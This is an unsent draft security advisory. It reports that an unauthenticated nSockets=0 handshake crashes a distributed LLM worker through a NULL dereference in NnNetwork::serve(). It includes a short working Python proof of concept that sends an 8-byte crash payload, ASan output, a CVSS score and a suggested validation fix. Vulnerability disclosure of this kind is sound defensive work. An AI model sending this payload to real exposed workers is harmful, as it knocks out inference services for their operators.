Status: NOT SUBMITTED — deferred by operator decision on 2026-12-17. Draft retained for future use.

Title: [Security] Unauthenticated `nSockets=0` handshake crashes worker via NULL pointer dereference in `NnNetwork::serve()`

Body:

## Summary

`NnNetwork::serve()` reads the attacker-controlled `nSockets` field from the
incoming worker-handshake packet and uses it as a `std::vector` size, then
immediately writes to `sockets[0]`. Sending `nSockets = 0` makes the vector
empty, so the operation targets the null data pointer and terminates the worker
with SIGSEGV. The worker listens on `0.0.0.0:9990` by default and the handshake
has no authentication.

## Affected code

`src/nn/nn-network.cpp`:

```cpp
// :297 NnNetwork::serve()
readSocket(rootSocketFd, &nSockets, sizeof(nSockets));   // untrusted
NnUint nNodes = nSockets - 1;                            // 0xffffffff when 0
readSocket(rootSocketFd, &nodeIndex, sizeof(nodeIndex));

std::vector<NnSocket> sockets(nSockets);                 // size 0
sockets[0].assign(rootSocket.release());                 // :313 -> NULL
```

`NnSocket::assign()` at `:284` dereferences `this` first in
`assert(this->fd == -1)` and then writes `this->fd = fd` when `NDEBUG` is set.

## Reproduction

Tested on `main`, commit `208a14463dfe7ac9b049269170445d48d67c3884`, Linux
x86-64, GCC 13.3.

```sh
make -j8 ddllm
./ddllm worker --port 9990 &
python3 - <<'PY'
import socket, struct
s = socket.create_connection(("127.0.0.1", 9990), timeout=3)
s.sendall(struct.pack("<II", 0, 0))   # nSockets = 0, nodeIndex = 0
s.close()
PY
# worker exits with SIGSEGV (exit status -11 / 139)
```

ASan build (`make clean && DEBUG=1 make -j8 ddllm`) aborts with:

```
ERROR: AddressSanitizer: SEGV on unknown address 0x000000000000
    #0 NnSocket::assign(int) src/nn/nn-network.cpp:285
    #1 NnNetwork::serve(char const*, int) src/nn/nn-network.cpp:313
    #2 runDiffusionGemmaWorker(DiffusionGemmaCliArgs*) src/diffusion-gemma-app.cpp:251
```

Full logs and the PoC script are at
`https://github.com/xy-su17/xinyusu-security-advisories/tree/main/36_distributed_diffusion_llm_nsockets_null`.

## Impact

Any host that can reach the worker port can crash the worker with one 8-byte
TCP payload, repeatedly. In a multi-node deployment the root node cannot
progress until the worker is restarted, so all inference requests sharing that
worker are disrupted. CVSS v3.1: `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = 7.5
(High).

## Note on the sibling project

The same author's `b4rtaz/distributed-llama` contains a similar handshake
issue; this report is about a separate repository (this one) with its own
source tree, entry point (`runDiffusionGemmaWorker`) and line numbers, and
needs its own fix here.

## Suggested fix

Validate the handshake before constructing/indexing the socket array:

```cpp
if (nSockets < 2 || nodeIndex >= nSockets - 1)
    throw NnConnectionSocketException("invalid worker handshake");
```

Also bound `hostLen` before `new char[hostLen]` in the same handshake.
